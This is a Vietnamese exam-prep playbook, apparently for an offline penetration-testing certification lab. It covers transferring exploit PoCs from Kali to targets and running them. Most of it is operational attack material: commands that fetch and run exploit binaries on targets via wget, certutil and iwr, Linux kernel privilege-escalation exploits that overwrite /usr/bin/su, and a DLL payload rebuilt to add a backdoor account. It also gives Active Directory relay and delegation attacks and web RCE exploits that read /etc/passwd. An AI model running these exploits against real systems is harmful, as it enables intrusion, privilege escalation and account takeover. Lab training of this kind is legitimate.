# 17. CHẠY POC OFFLINE & TINH CHỈNH THAM SỐ

> Bối cảnh: phòng thi là mạng riêng, mục tiêu nội bộ, **không có Internet**.
> Mọi PoC/tool đã được tải sẵn trên Kali tại `/home/kali/OnThi_2026`.
> Tài liệu này hướng dẫn: chuyển file, sửa tham số, chạy PoC, kiểm tra kết quả.

## 1. Nguyên tắc offline

1. **Kali là kho PoC/tool**: không cần Internet; `source /home/kali/OnThi_2026/env.sh`.
2. **Target không tải được từ Internet**: phải đẩy file từ Kali sang target (HTTP/SMB/base64/upload).
3. **Target Linux có gcc**: ưu tiên upload source `.c` rồi compile tại chỗ nếu binary không tương thích.
4. **Target Windows**: ưu tiên prebuilt `.exe/.dll`; nếu chỉ có source, dùng PowerShell/C# hoặc mingw (C).
5. **PoC chạy trên Kali** (web/AD/Python) chỉ cần trỏ tới IP nội bộ; nếu qua pivot dùng `proxychains`/Ligolo.
6. **Listener/reverse shell**: đặt `LHOST` = IP mà target nhìn thấy (Kali, IP tun Ligolo, hoặc IP pivot).

## 2. Chuẩn bị Kali

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026
./check_env.sh
cp vars.example.sh vars.sh
nano vars.sh        # sửa IP range/domain/user/pass thực tế
source vars.sh
```

Kiểm tra dependency offline:

```bash
python3 - <<'EOF'
for m in ['requests','cryptography','Crypto','ldap3','impacket','dns','asn1crypto','jwt','pykeepass','psutil','colorama','bs4','lxml','yaml','paramiko']:
    try: __import__(m); print('OK', m)
    except Exception as e: print('MISS', m, e)
EOF
java -version
node --version 2>/dev/null || true
nuclei -version
```

- `nuclei-templates` đã có tại `/home/kali/nuclei-templates` (14.000+ template).
- `ysoserial-all.jar` tại `/home/kali/OnThi_2026/tools/web/ysoserial-all.jar`.
- Java 25 có sẵn; nếu PoC Java cần `--add-opens`, dùng như hướng dẫn repo.

## 3. Chuyển file Kali -> target (không Internet)

### 3.1 HTTP server trên Kali

```bash
cd /home/kali/OnThi_2026
python3 -m http.server 8000 --bind 0.0.0.0
# hoặc
./scripts/serve.sh 8000
```

Target Linux:

```bash
wget http://<KALI>:8000/PoC/dirtyfrag/exp.c -O /tmp/exp.c
curl -s http://<KALI>:8000/PoC/copy-fail-c/exploit -o /tmp/exploit && chmod +x /tmp/exploit
```

Target Windows:

```cmd
certutil -urlcache -split -f http://<KALI>:8000/PoC/RoguePlanet/RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
powershell -c "iwr http://<KALI>:8000/PoC/CVE-2026-50343-InstallService-EoP/exploit.ps1 -OutFile C:\Windows\Temp\exploit.ps1"
```

### 3.2 Nếu target không gọi được Kali

- Ligolo: `listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:8000 --tcp`; target gọi `http://<PIVOT_IP>:8000/...`.
- Chisel: `chisel client <KALI>:8000 0.0.0.0:8000:127.0.0.1:8000` (client local forward).
- SSH: `ssh -R 0.0.0.0:8000:127.0.0.1:8000 user@pivot -N -f`.
- socat: `socat TCP-LISTEN:8000,fork TCP:<KALI>:8000 &`.

### 3.3 SMB share (Windows)

```bash
impacket-smbserver share /home/kali/OnThi_2026/PoC -smb2support
```

```cmd
copy \\<KALI>\share\RoguePlanet\RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
```

### 3.4 evil-winrm upload

```text
upload /home/kali/OnThi_2026/PoC/RoguePlanet/RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
upload /home/kali/OnThi_2026/PoC/CVE-2026-50343-InstallService-EoP/isp_exploit.dll C:\Users\Public\isp_exploit.dll
```

### 3.5 Base64 (khi chỉ có shell, không có HTTP/SMB)

```bash
# Kali: encode
base64 -w0 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py > /tmp/cf.b64
cat /tmp/cf.b64
```

Target Linux:

```bash
echo '<BASE64>' | base64 -d > /tmp/cf.py
python3 /tmp/cf.py
```

Target Windows:

```powershell
[IO.File]::WriteAllBytes('C:\Windows\Temp\file.exe', [Convert]::FromBase64String('<BASE64>'))
```

## 4. Bảng tinh chỉnh PoC trọng tâm

### 4.1 Linux kernel LPE

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| CopyFail Python (`PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py`) | Target Linux | Hardcode `/usr/bin/su` + `su`; không cần IP | `python3 /tmp/copy_fail_exp.py` |
| CopyFail C (`PoC/copy-fail-c/exploit`) | Target Linux | Binary static đã build; target cần x86_64 | `chmod +x /tmp/exploit; /tmp/exploit` |
| DirtyFrag (`PoC/dirtyfrag/exp.c`) | Target Linux | Compile tại chỗ; hardcode `/usr/bin/su` | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` |
| Fragnesia Python (`PoC/linux-lpe-2026/pocs/CVE-2026-46300-fragnesia/CVE-2026-46300.py`) | Target Linux | Hardcode `/usr/bin/su` | `python3 CVE-2026-46300.py` |
| Fragnesia C (`PoC/v12-security-pocs/fragnesia/fragnesia.c`) | Target Linux | Compile; hardcode `/usr/bin/su` | `gcc -O2 -w fragnesia.c -o exp && ./exp; /usr/bin/su` |
| DirtyClone (`PoC/CVE-2026-43503/CVE-2026-43503.c`) | Target Linux | Compile; hardcode `/usr/bin/su` | `gcc -O2 -o dc CVE-2026-43503.c && ./dc` |
| pedit COW (`PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/`) | Target Linux | Compile; Ubuntu dùng `--ubuntu` | `make; ./packet_edit_meme` |
| ptrace (`PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/`) | Target Linux | Compile; chạy user thường | `gcc -O2 -o pt CVE-2026-46333.c && ./pt` |
| CVE-2024-1086 (`PoC/CVE-2024-1086/`) | Target Linux | Compile `make` | `make && ./exploit` |
| CVE-2025-32463 (`PoC/CVE-2025-32463-sudo-chwoot/`) | Target Linux | Chạy script; cần gcc | `chmod +x sudo-chwoot.sh; ./sudo-chwoot.sh` |

**Lưu ý:** các PoC page-cache sửa `/usr/bin/su` trong RAM; **không reboot**. Nếu target không có Python, dùng bản C (CopyFail C, Fragnesia C).

### 4.2 Windows

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| RoguePlanet (`PoC/RoguePlanet/RoguePlanet.exe`) | Windows target | Không cần tham số | `RoguePlanet.exe` (chạy user thường, kiên nhẫn) |
| Dark Elevator (`PoC/CVE-2026-50343-InstallService-EoP/`) | Windows target | `-PayloadDll` đường dẫn DLL | `powershell -ep bypass -File .\exploit.ps1 -PayloadDll "C:\Users\Public\isp_exploit.dll"` |
| TrustedHive (`PoC/TrustedHive/bin/x64_TrustedHive_Boring_Console.exe`) | Windows target | `<input_file> <output_path>` | `.\x64_TrustedHive_Boring_Console.exe payload.exe C:\Windows\System32\poc.dll` |
| TrustedDpx (`PoC/CVE-2026-81963-TrustedDpx/bin/`) | Windows target | Sửa `TARGET_USER`/`FALLBACK_*` rồi build lại; đặt MSU cùng thư mục | xem mục 4.3 |
| BadSuccessor (`PoC/BadSuccessor-PoC/`) | Windows target (PowerShell) | `-TargetUser`, `-OU`, `-RubeusPath` | `Import-Module .\src\Invoke-BadSuccessor.ps1; Invoke-BadSuccessor -CheckOnly` |
| CVE-2025-29824 (`PoC/CVE-2025-29824/`) | Windows target | Build MSVC; chọn `win10_poc`/`win11_poc` | xem README repo |
| CVE-2025-62215 (`PoC/CVE-2025-62215_Windows_Kernel_PE/`) | Windows target | Build MSVC | xem README repo |

### 4.3 TrustedDpx build lại với user/pass của bạn

```bash
cd /home/kali/OnThi_2026/PoC/CVE-2026-81963-TrustedDpx
cp dpx_payload.c /tmp/dpx_payload.c
sed -i 's/FALLBACK_ACCOUNT/pwn/; s/CHANGE_ME_STRONG_PASSWORD/P@ssw0rd!/' /tmp/dpx_payload.c
x86_64-w64-mingw32-gcc -O2 -shared /tmp/dpx_payload.c -lnetapi32 -ladvapi32 -o bin/dpx.dll
# dpx_client.exe + dpx_watcher.exe đã build sẵn trong bin/
```

Chạy trên Windows (đặt file `.msu` cùng thư mục):

```cmd
dpx_watcher.exe C:\CVE-2026-81963 .\dpx.dll 180
dpx_client.exe C:\CVE-2026-81963\windows11.0-kb5122880-x64.msu C:\CVE-2026-81963
```

### 4.4 AD

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| Certighost (`PoC/CVE-2026-54121/certighost.py`) | Kali | `-d`, `-u`, `-p`, `--dc-ip`, `--ca-ip` (nếu cần) | `sudo python3 certighost.py -d $DOMAIN -u $USER -p '$PASS' --dc-ip $DC_IP` |
| LDAP Switcheroo (`PoC/CVE-2026-70229/CVE-2026-70229.py`) | Kali | `-t ldap://DC`, `-u`, `-p`, `-d`, `--delegate-to`, `--listen-ip` | `python3 CVE-2026-70229.py -t ldap://$DC_IP -u $USER -p '$PASS' -d $DOMAIN --rbcd --delegate-to 'CTRL01$' --listen-ip $KALI_IP` |
| NTLM Reflection (`PoC/CVE-2025-33073/CVE-2025-33073.py`) | Kali | `-u 'DOMAIN\user'`, `-p`, `-d KALI_IP`, `--dns-ip`, `--dc-fqdn`, `--target`, `--target-ip` | xem mục 4.5 |
| BadSuccessor | Windows target | `-TargetUser`, `-OU`, `-RubeusPath` | xem README `BadSuccessor-PoC` |

### 4.5 NTLM Reflection mẫu

```bash
python3 /home/kali/OnThi_2026/PoC/CVE-2025-33073/CVE-2025-33073.py \
  -u "$DOMAIN\\$USER" -p "$PASS" \
  -d $KALI_IP --dns-ip $DC_IP --dc-fqdn "dc.$DOMAIN" \
  --target "win.$DOMAIN" --target-ip $WIN_IP
```

### 4.6 Web / app PoCs

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| PHP2Shell (`PoC/php2shell-.../poc_109618.py`) | Kali | `-u` URL, `-c` lệnh (<=14 byte), `--fetch` | `python3 poc_109618.py -u http://$TARGET_IP/index.php -c 'id>px.php' --fetch /px.php` |
| NemesIIS (`PoC/CVE-2026-142748/poc.py`) | Kali | `--target` URL | `python3 poc.py --target http://$TARGET_IP` |
| GitLab (`PoC/CVE-2026-85706/exploit.py`) | Kali | target URL, `--read`, `--project` | `python3 exploit.py http://$TARGET_IP --read /etc/passwd` |
| React2Shell (`PoC/react2shell-poc/react2shell-poc.py`) | Kali | `-t` URL, `-c` lệnh, `--lhost/--lport` | `python3 react2shell-poc.py -t http://$TARGET_IP -c id` |
| Tomcat 2026-34486 (`PoC/cve_exps/tomcat-cve-2026-34486/`) | Kali | target host, port 4000, payload file | `python3 exp.py check $TARGET_IP 4000` |
| TeamCity 2026-63077 (`PoC/cve_exps/teamcity-cve-2026-63077/`) | Kali | URL, `--cmd`, `--webroot-relative` | `python3 exp.py exploit http://$TARGET_IP:8111 --cmd 'id' --webroot-relative ../webapps/ROOT` |
| WordPress 2026-14282 (`PoC/cve_exps/godam-wp-cve-2026-14282/`) | Kali | `-u` URL, `--cmd` | `python3 exp.py -u 'http://$TARGET_IP/?page_id=7' --cmd 'id'` |
| ColdFusion 2026-48282 (`PoC/cve_exps/coldfusion-cve-2026-48282/`) | Kali | `--url`, `--cmd` | `python3 exp.py --url http://$TARGET_IP:8500 --cmd 'id;whoami'` |
| FUXA 2026-25938 (`PoC/cve_exps/fuxa-cve-2026-25938/`) | Kali | target URL | `python3 exp.py check http://$TARGET_IP:1881` |
| Marimo 2026-39987 (`PoC/cve_exps/marimo-cve-2026-39987/`) | Kali | URL | `python3 exp.py exploit http://$TARGET_IP:2718 'id'` |
| MCPJam 2026-23744 (`PoC/cve_exps/mcpjam-cve-2026-23744/`) | Kali | URL, `--cmd` | `python3 exp.py http://$TARGET_IP:6274 exploit --cmd 'id'` |
| Roundcube 2025-49113 (`PoC/CVE-2025-49113/`) | Kali | URL, user, pass, cmd | `python3 CVE-2025-49113.py http://$TARGET_IP user@domain pass id` |
| Craft CMS 2025-32432 (`PoC/CVE-2025-32432/`) | Kali | URL, cmd | `python3 exploit.py -u http://$TARGET_IP -c 'id'` |
| PHP-CGI 2024-4577 (`PoC/CVE-2024-4577/`) | Kali | URL, PHP code | `python3 watchTowr-vs-php_cve-2024-4577.py -c "<?php system('id');?>" -t http://$TARGET_IP/test.php` |
| Jenkins 2024-23897 (`PoC/CVE-2024-23897/`) | Kali | URL, file | `python3 jenkins_fileread.py --url http://$TARGET_IP:8080 --file /etc/passwd` |
| TeamCity 2024-27198 (`PoC/RCity-CVE-2024-27198/`) | Kali | URL, cmd | `python3 RCity.py -t http://$TARGET_IP:8111 -c id` |
| CrushFTP 2024-4040 (`PoC/CrushFTP-CVE-2024-4040-illdeed/`) | Kali | URL, username | `python3 CVE-2024-4040.py http://$TARGET_IP:8080 --valid_username crushadmin` |
| SAP 2025-31324 (`PoC/CVE-2025-31324_PoC/`) | Kali | host/port/file/trigger | xem README repo |
| ServiceNow 2024-4879 (`PoC/CVE-2024-4879/`) | Kali | `nuclei -t servicenow.yaml` | `nuclei -t servicenow.yaml -l targets.txt` |

## 5. Prebuilt / offline binaries

| Thư mục | File | Ghi chú |
|---|---|---|
| `PoC/RoguePlanet/` | `RoguePlanet.exe` | Prebuilt |
| `PoC/CVE-2026-50343-InstallService-EoP/` | `exploit.ps1`, `isp_exploit.dll` | Chạy PowerShell |
| `PoC/TrustedHive/bin/` | `x64_TrustedHive_Boring_Console.exe` | Prebuilt |
| `PoC/CVE-2026-81963-TrustedDpx/bin/` | `dpx_client.exe`, `dpx_watcher.exe`, `dpx.dll` | Đã build bằng mingw |
| `PoC/CVE-2026-43503/` | source C | Compile trên target |
| `PoC/copy-fail-c/` | `exploit`, `exploit-passwd` | Static binary |
| `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` | `packet_edit_meme`, `test_cve` | Đã build |
| `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` | source C | Compile trên target |
| `PoC/v12-security-pocs/fragnesia/` | `fragnesia.c` | Compile trên target |
| `tools/windows/` | GodPotato, PrintSpoofer, Rubeus, SharpHound... | Prebuilt |
| `tools/web/ysoserial-all.jar` | Java | Dùng cho Tomcat/Java deserialization |

## 6. Compile trên target Linux (không Internet)

```bash
# Upload source
wget http://<KALI>:8000/PoC/dirtyfrag/exp.c -O /tmp/exp.c
gcc -O0 -Wall -o /tmp/exp /tmp/exp.c -lutil
chmod +x /tmp/exp
/tmp/exp
```

- Target có `gcc` theo đề.
- Nếu thiếu `-lutil`, bỏ `-lutil` (DirtyFrag cần `-lutil`).
- Với PoC static, upload binary đã build trên Kali nếu cùng kiến trúc x86_64.

## 7. Compile Windows PoC bằng mingw trên Kali

```bash
# DLL hijack
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32

# TrustedDpx
cd /home/kali/OnThi_2026/PoC/CVE-2026-81963-TrustedDpx
x86_64-w64-mingw32-gcc -O2 -municode dpx_client.c -lole32 -loleaut32 -ladvapi32 -luuid -o bin/dpx_client.exe
x86_64-w64-mingw32-gcc -O2 -municode dpx_watcher.c -o bin/dpx_watcher.exe
x86_64-w64-mingw32-gcc -O2 -shared dpx_payload.c -lnetapi32 -ladvapi32 -o bin/dpx.dll
```

- Kiểm tra kiến trúc: `file bin/*.exe` -> `PE32+ ... x86-64`.
- PoC C++ cần MSVC/Visual Studio hoặc mingw g++ (chưa cài) -> dùng prebuilt nếu có.

## 8. Kiểm tra PoC đã đúng chưa

1. `python3 -m py_compile script.py` (Python).
2. `gcc ...` không lỗi (C).
3. `file binary` đúng kiến trúc.
4. Chạy `--help` nếu có.
5. Chạy `check`/`probe` trước khi `exploit`.
6. Xác nhận bằng marker/shell/flag; không chỉ dựa vào response 200.
7. Lưu output vào `notes/`.

## 9. Lỗi thường gặp

| Lỗi | Xử lý |
|---|---|
| `ModuleNotFoundError` | Kiểm tra import; cài sẵn bằng pip trước kỳ thi; dùng Python venv nếu cần |
| `No such file or directory` | Sai đường dẫn; dùng đường dẫn tuyệt đối |
| `Connection refused` | Target chưa mở port, sai IP, firewall, tunnel chưa đúng |
| `Permission denied` | `chmod +x`; chạy đúng user; Windows cần quyền |
| `gcc: command not found` | Target không có gcc? Đề nói có; thử upload binary static |
| `Illegal instruction`/`Exec format error` | Sai kiến trúc; upload source và compile lại |
| `KRB_AP_ERR_SKEW` | Đồng bộ giờ (`ntpdate`/`faketime`) |
| `Timeout` khi exploit | Kiểm tra listener/LHOST; target có gọi về được không |
| PoC chạy nhưng không root | Kiểm tra version/kernel, đọc README, thử PoC khác |
| `nuclei` không có template | Dùng `/home/kali/nuclei-templates`; chạy `nuclei -u ... -t ...` |

## 10. Nhập lại range/domain (khi vào phòng thi)

```bash
cp /home/kali/OnThi_2026/vars.example.sh /home/kali/OnThi_2026/vars.sh
nano /home/kali/OnThi_2026/vars.sh
source /home/kali/OnThi_2026/vars.sh
```

Sau đó dùng biến:

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 $TARGET_IP
nxc smb $DC_IP -u "$USER" -p "$PASS"
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -vulnerable
python3 /home/kali/OnThi_2026/PoC/CVE-2026-54121/certighost.py -d $DOMAIN -u $USER -p "$PASS" --dc-ip $DC_IP
```

## 11. Quy trình chạy PoC chuẩn

1. Xác định PoC phù hợp (dấu hiệu/version).
2. Chọn chạy trên Kali hay target.
3. Sửa tham số (IP/URL/user/pass/LHOST/path).
4. Upload nếu cần; compile nếu cần.
5. Chạy `check`/`probe` trước.
6. Chạy `exploit`; mở listener trước nếu reverse shell.
7. Xác nhận `id`/`whoami`/marker/flag.
8. Lưu output + screenshot; ghi chú.
